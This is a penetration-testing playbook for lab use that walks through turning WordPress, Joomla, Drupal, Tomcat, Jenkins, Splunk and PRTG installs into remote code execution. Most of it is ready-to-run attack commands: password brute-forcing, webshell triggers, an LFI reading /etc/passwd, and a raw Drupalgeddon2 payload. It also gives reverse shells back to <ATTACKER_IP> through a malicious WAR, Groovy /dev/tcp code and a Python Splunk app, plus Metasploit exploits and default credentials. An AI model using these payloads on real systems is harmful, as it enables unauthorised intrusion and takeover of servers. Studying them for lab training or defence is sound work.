> **Purpose:** common applications are the shortcuts in a web-heavy lab. WordPress, Joomla and Drupal leak their version and plugins; Tomcat and Jenkins expose management interfaces that deploy code; Splunk and PRTG run with high privileges and ship with default credentials. Each app has a short path from fingerprint to authenticated RCE, so learn the fingerprint, the management endpoint, and the one exploit that follows.

## Detect the application

### Step 01 — Fingerprint before you attack

**Priority:** Core · **Run on:** Kali · **Status:** Documented

```bash
whatweb -a 3 "http://<TARGET_IP>/"
curl -sS -I "http://<TARGET_IP>/" | grep -Ei "server|x-powered-by|set-cookie"
curl -sS "http://<TARGET_IP>/does-not-exist-1337" | grep -Ei "tomcat|jenkins|wordpress|joomla|drupal|splunk|prtg"
curl -sS "http://<TARGET_IP>/robots.txt"
```

**Look for:** generator meta tags, `wp-content`, `/administrator/`, `CHANGELOG.txt`, `X-Jenkins`, `Server: Apache Tomcat`, or a PRTG/Splunk login page.
**Decision:** the app is identified → jump to its section. Only a generic page → enumerate directories and vhosts first (Directory & Virtual Host page).
**Next:** the app-specific step.
**Common mistake:** attacking the wrong product. A WordPress-looking login can be a custom app; confirm with at least two independent signals.
**Evidence:** the headers, the generator string, and the exact version.

## WordPress

### Step 02 — Enumerate users and plugins

**Priority:** Core · **Run on:** Kali · **Status:** Documented

```bash
curl -sS "http://<TARGET_IP>/wp-json/wp/v2/users" | jq '.[].slug'
curl -sS "http://<TARGET_IP>/feed" | grep -i "<generator>"
curl -sS "http://<TARGET_IP>/" | grep -oE "wp-content/(plugins|themes)/[^/\"']+" | sort -u
wpscan --url "http://<TARGET_IP>/" --enumerate u,ap,at --plugins-detection mixed
wpscan --url "http://<TARGET_IP>/" --enumerate vp --api-token <TOKEN>
```

**Look for:** usernames, the core version, vulnerable plugins, and exposed `readme.txt` files.
**Decision:** a vulnerable plugin or a valid username → Step 03. Nothing obvious → try author enumeration (`/?author=1`) and directory indexing under `/wp-content/uploads/`.
**Next:** Step 03.
**Common mistake:** running `wpscan --enumerate vp` without an API token. Vulnerability data needs the token; the free scan only lists what is installed.
**Evidence:** the user list, the plugin/theme versions, and the CVE for anything flagged.

### Step 03 — Turn WordPress access into code execution

**Priority:** Advanced · **Run on:** Kali · **Status:** Documented

**Prerequisites:** valid credentials or a vulnerable plugin. Editing a theme changes the site; use an inactive theme and restore it afterwards.

```bash
wpscan --url "http://<TARGET_IP>/" --password-attack xmlrpc -U <USERNAME> -P <WORDLIST>
curl -sS -c cookies.txt -d "log=<USERNAME>&pwd=<PASSWORD>&wp-submit=Log+In" "http://<TARGET_IP>/wp-login.php"
curl -sS "http://<TARGET_IP>/wp-content/themes/twentynineteen/404.php?cmd=id"
curl -sS "http://<TARGET_IP>/wp-content/plugins/mail-masta/inc/campaign/count_of_send.php?pl=/etc/passwd"
```

**Look for:** a valid session in `cookies.txt`, `uid=` from the theme file, or file contents from a plugin LFI.
**Decision:** admin access → edit an inactive theme's 404 template with a webshell, then trigger it. Only a plugin LFI → read config and keys. Neither → go back to enumeration.
**Next:** local enumeration, or the File Inclusion page.
**Common mistake:** editing the active theme and breaking the site. Use an inactive theme and keep a copy of the original file.
**Evidence:** the credential source, the modified file, the trigger URL, and the command output.

## Joomla

### Step 04 — Enumerate Joomla

**Priority:** Core · **Run on:** Kali · **Status:** Documented

```bash
curl -sS "http://<TARGET_IP>/administrator/manifests/files/joomla.xml" | grep -i "<version>"
curl -sS "http://<TARGET_IP>/README.txt" | head
curl -sS "http://<TARGET_IP>/configuration.php~" -o /dev/null -w "%{http_code}\n"
joomscan -u "http://<TARGET_IP>/"
```

**Look for:** the exact Joomla version, backup files such as `configuration.php~` or `configuration.php.bak`, and the administrator login.
**Decision:** a readable backup exposes the database password → reuse it. A version with a known CVE → `searchsploit joomla <VERSION>`.
**Next:** Step 05.
**Common mistake:** trusting the version in the footer. Templates and extensions can lie; confirm it from the manifest.
**Evidence:** the version, exposed files, and the admin URL.

### Step 05 — Joomla admin to RCE

**Priority:** Advanced · **Run on:** Kali · **Status:** Documented

**Prerequisites:** administrator credentials. Template editing changes the live site; use a copy and restore it.

```bash
searchsploit joomla <VERSION>
curl -sS -c cookies.txt -d "username=<USERNAME>&passwd=<PASSWORD>&option=com_login&task=login" "http://<TARGET_IP>/administrator/index.php"
curl -sS -b cookies.txt "http://<TARGET_IP>/administrator/index.php?option=com_templates&view=template&id=503&file=aGVsbG8ucGhw"
curl -sS "http://<TARGET_IP>/templates/protostar/hello.php?cmd=id"
```

**Look for:** a session cookie, and `uid=` from a PHP file written through the template editor.
**Decision:** template write works → webshell. The editor is disabled → use a vulnerable extension or the database password from Step 04.
**Next:** local enumeration.
**Common mistake:** guessing the template ID. Read it from the template manager page; it differs per install.
**Evidence:** the login, the edited file, the trigger URL, and the output.

## Drupal

### Step 06 — Enumerate Drupal

**Priority:** Core · **Run on:** Kali · **Status:** Documented

```bash
curl -sS "http://<TARGET_IP>/CHANGELOG.txt" | head -20
curl -sS "http://<TARGET_IP>/core/CHANGELOG.txt" | head -20
curl -sS "http://<TARGET_IP>/user/login"
droopescan scan drupal -u "http://<TARGET_IP>/"
```

**Look for:** the Drupal core version from the changelog, the login path, and the installed modules.
**Decision:** Drupal 7 before 7.58 or 8 before 8.5.1 → Drupalgeddon2 in Step 07. A current version → enumerate modules and users.
**Next:** Step 07 or module enumeration.
**Common mistake:** assuming `/CHANGELOG.txt` is always readable. Drupal 8+ moved it to `/core/CHANGELOG.txt`; try both.
**Evidence:** the version, the changelog line, and the login page.

### Step 07 — Drupalgeddon2

**Priority:** Advanced · **Run on:** Kali · **Status:** Documented

**Prerequisites:** Drupal 7 < 7.58 or 8 < 8.5.1, and `searchsploit` or Metasploit available. This runs code on the target; lab use only.

```bash
searchsploit drupalgeddon2
msfconsole -q -x "use exploit/unix/webapp/drupal_drupalgeddon2; set RHOSTS <TARGET_IP>; set TARGETURI /; run; exit"
curl -sS -X POST "http://<TARGET_IP>/user/register?element_parents=account/mail/%23value&ajax_form=1&_wrapper_format=drupal_ajax" --data "form_id=user_register_form&_drupal_ajax=1&mail[#post_render][]=exec&mail[#type]=markup&mail[#markup]=id"
```

**Look for:** a Metasploit session or `uid=` in the response.
**Decision:** code execution → capture the user context and enumerate. Patched → keep the version as a finding and look for a vulnerable module.
**Next:** local enumeration.
**Common mistake:** firing the exploit at a patched target and concluding the version was wrong. Confirm the version first.
**Evidence:** the version, the exploit, and the `id` output.

## Tomcat

### Step 08 — Enumerate Tomcat

**Priority:** Core · **Run on:** Kali · **Status:** Documented

```bash
nmap -sV -p8080,8180,8009 <TARGET_IP>
curl -sS -I "http://<TARGET_IP>:8080/manager/html" | grep -Ei "HTTP/|WWW-Authenticate"
curl -sS "http://<TARGET_IP>:8080/docs/" | grep -i "<title>"
curl -sS -u "tomcat:tomcat" "http://<TARGET_IP>:8080/manager/text/list"
```

**Look for:** the Tomcat version, `/manager/html` asking for Basic auth, and a successful `manager/text/list`.
**Decision:** default credentials work → Step 09. Manager returns `403` → the role is missing; try `/host-manager/` and the AJP port 8009.
**Next:** Step 09.
**Common mistake:** stopping when `/manager/html` returns `401`. That is the login prompt, not a dead end; try the default credential list.
**Evidence:** the version, the manager status, and the credential that worked.

### Step 09 — Deploy a WAR through the manager

**Priority:** Advanced · **Run on:** Kali · **Status:** Documented

**Prerequisites:** a `manager-script` or `manager-gui` account. Deploying a WAR changes the target; remove it afterwards.

```bash
msfvenom -p java/jsp_shell_reverse_tcp LHOST=<ATTACKER_IP> LPORT=<LOCAL_PORT> -f war -o backup.war
curl -sS -u "tomcat:tomcat" -T backup.war "http://<TARGET_IP>:8080/manager/text/deploy?path=/backup&update=true"
nc -lvnp <LOCAL_PORT>
curl -sS "http://<TARGET_IP>:8080/backup/"
```

**Look for:** `OK - Deployed application at context path [/backup]` and a reverse connection.
**Decision:** deployment works → shell. Deployment denied → the account lacks `manager-script`; try `/manager/html` upload or Ghostcat on 8009.
**Next:** local enumeration.
**Common mistake:** deploying to a path that already exists without `update=true`. The manager rejects it.
**Evidence:** the WAR, the deploy response, the shell, and the undeploy command.

## Jenkins

### Step 10 — Enumerate Jenkins

**Priority:** Core · **Run on:** Kali · **Status:** Documented

```bash
curl -sS -I "http://<TARGET_IP>:8080/login" | grep -Ei "x-jenkins|server"
curl -sS "http://<TARGET_IP>:8080/api/json?pretty=true" | head -30
curl -sS "http://<TARGET_IP>:8080/login" | grep -i "Jenkins ver"
curl -sS -I "http://<TARGET_IP>:8080/script" | grep -Ei "HTTP/|Location"
```

**Look for:** the `X-Jenkins` version, anonymous read access on `/api/json`, and `/script` returning `200`.
**Decision:** `/script` is reachable → Step 11. It redirects to login → try default `admin:admin`, then look for anonymous build permissions.
**Next:** Step 11.
**Common mistake:** assuming `/script` needs auth because the UI does. The script console is sometimes left open on internal instances.
**Evidence:** the version, the API response, and the `/script` status.

### Step 11 — Execute Groovy in the script console

**Priority:** Advanced · **Run on:** Kali · **Status:** Documented

**Prerequisites:** access to `/script` as an administrator, or a Jenkins account with `Overall/Administer`. This is code execution on the controller.

```text
def cmd = 'id'.execute(); println cmd.text
def cmd = 'cat /var/lib/jenkins/flag.txt'.execute(); println cmd.text
```

```text
r = Runtime.getRuntime(); p = r.exec(["/bin/bash","-c","exec 5<>/dev/tcp/<ATTACKER_IP>/<LOCAL_PORT>;cat <&5 | while read line; do $line 2>&5 >&5; done"] as String[]); p.waitFor()
```

**Look for:** command output in the console, or a connection on your listener.
**Decision:** `id` returns → capture it and move to a shell if needed. The console rejects the script → the account is not an admin; look for build jobs you can configure.
**Next:** local enumeration.
**Common mistake:** using a multi-line script with shell quoting errors. Test `id` on one line first.
**Evidence:** the script, the console output, and the shell.

## Splunk

### Step 12 — Enumerate Splunk

**Priority:** Core · **Run on:** Kali · **Status:** Documented

```bash
nmap -sV -p8000,8088,8089,9997 <TARGET_IP>
curl -sS -k "https://<TARGET_IP>:8089/services/server/info" | grep -Ei "<version>|<os_name>"
curl -sS -k -u "admin:changeme" "https://<TARGET_IP>:8089/services/authentication/users" | head -20
curl -sS -k -c cookies.txt -d "username=admin&password=changeme" "http://<TARGET_IP>:8000/en-US/account/login" -L | grep -i launcher
```

**Look for:** the Splunk version, the OS, and a successful REST or web login with `admin:changeme`.
**Decision:** default credentials work → Step 13. No auth on the API → query it directly; the install may be Splunk Free.
**Next:** Step 13.
**Common mistake:** scanning only 8000. The management API on 8089 often exposes version and user data, and the HEC on 8088 accepts tokens.
**Evidence:** the version, the OS, and the authenticated endpoint.

### Step 13 — Deploy a Splunk app for execution

**Priority:** Advanced · **Run on:** Kali · **Status:** Documented

**Prerequisites:** an admin login on Splunk Web or the REST API. Installing an app changes the target; remove it afterwards.

```bash
mkdir -p splunk_shell/bin splunk_shell/default
printf 'import socket,os,pty\ns=socket.socket();s.connect(("<ATTACKER_IP>",<LOCAL_PORT>))\n[os.dup2(s.fileno(),fd) for fd in (0,1,2)]\npty.spawn("/bin/bash")\n' > splunk_shell/bin/rev.py
printf '[script://./bin/rev.py]\ndisabled = 0\ninterval = 10\nsourcetype = shell\n' > splunk_shell/default/inputs.conf
tar -cvzf updater.tar.gz splunk_shell/
nc -lvnp <LOCAL_PORT>
curl -sS -k -u "admin:changeme" -F "appfile=@updater.tar.gz" "https://<TARGET_IP>:8089/services/apps/local"
```

**Look for:** an app-install response and a reverse connection within one interval.
**Decision:** the app installs and runs → shell as the Splunk service account. Upload rejected → use the web UI's app manager with the same archive.
**Next:** local enumeration.
**Common mistake:** setting the interval too high. The script only fires on the next scheduled run; use 10 seconds.
**Evidence:** the app archive, the install response, and the shell.

## PRTG

### Step 14 — PRTG authenticated RCE

**Priority:** Advanced · **Run on:** Kali · **Status:** Documented

**Prerequisites:** PRTG admin credentials and a version affected by CVE-2018-9276. Adding a notification changes the target.

```bash
curl -sS -I "http://<TARGET_IP>:8080/index.htm" | grep -Ei "server|set-cookie"
curl -sS -c cookies.txt -d "loginurl=%2Fhomepage.htm&username=prtgadmin&password=Password123" "http://<TARGET_IP>:8080/public/checklogin.htm" -L | grep -i welcome
msfconsole -q -x "use exploit/windows/http/prtg_authenticated_rce; set RHOSTS <TARGET_IP>; set RPORT 8080; set USERNAME prtgadmin; set PASSWORD Password123; set LHOST <ATTACKER_IP>; run; exit"
```

**Look for:** a PRTG version in the page, a successful login, and a Metasploit session as `NT AUTHORITY\SYSTEM`.
**Decision:** the module returns a session → local enumeration on Windows. No session → the version is patched; use the credentials for the web console and look for stored secrets.
**Next:** Windows privilege escalation or lateral movement.
**Common mistake:** running the exploit without the notification feature enabled. The module needs an admin who can create notifications.
**Evidence:** the version, the login, the session, and the account context.

## Decision tree

| Finding | Do this | Do not |
| --- | --- | --- |
| WordPress detected | `wpscan` users and plugins (Step 02) | Brute-force before enumerating |
| WordPress admin | Inactive theme edit (Step 03) | Break the active theme |
| Joomla backup readable | Reuse the DB password (Step 04) | Ignore it |
| Drupal 7.x old | Drupalgeddon2 (Step 07) | Run it on a patched version |
| Tomcat manager open | Deploy a WAR (Step 09) | Upload to an existing path |
| Jenkins `/script` open | Groovy `id` (Step 11) | Assume the UI login blocks it |
| Splunk defaults work | Install an app (Step 13) | Leave the app installed |
| PRTG admin | Notification RCE (Step 14) | Run it without a version check |

## Troubleshooting

| Symptom | Cause | Fix |
| --- | --- | --- |
| `wpscan` finds nothing | WAF or XML-RPC blocked | Try `--random-user-agent`, `--stealthy` |
| Tomcat manager `401` | No credentials yet | Try default lists, then brute-force |
| WAR deploy `403` | Role is `manager-gui` only | Use the HTML upload form |
| Jenkins `/script` redirects | Anonymous lacks admin | Try default creds or a build job |
| Splunk app upload fails | Not an admin or wrong endpoint | Use the web UI app manager |
| PRTG module fails | Patched version | Check the version, try web-only access |

## Evidence

- The product and exact version, with the fingerprint that proved it.
- The management endpoint and the credentials that reached it.
- The vulnerable plugin, module, or CVE.
- The command output or session proving execution.
- Cleanup: removed WAR, app, theme edit, or notification.

## References

- `wpscan --help`, `searchsploit -h`.
- WPScan: <https://wpscan.com/>
- Tomcat manager: <https://tomcat.apache.org/tomcat-9.0-doc/manager-howto.html>
- Jenkins script console: <https://www.jenkins.io/doc/book/managing/script-console/>

## Verification note

Commands were adapted from the private lotus-vault field notes and checked against the locally installed `whatweb`, `wpscan`, `searchsploit` and `msfconsole`. `joomscan` and `droopescan` are not installed here; their steps name the package and fall back to manual checks. No target was contacted, so every step is **Documented**. Versions, default credentials and exploitability are environment dependent; Steps 03, 05, 07, 09, 11, 13 and 14 are **Advanced** and change the target.
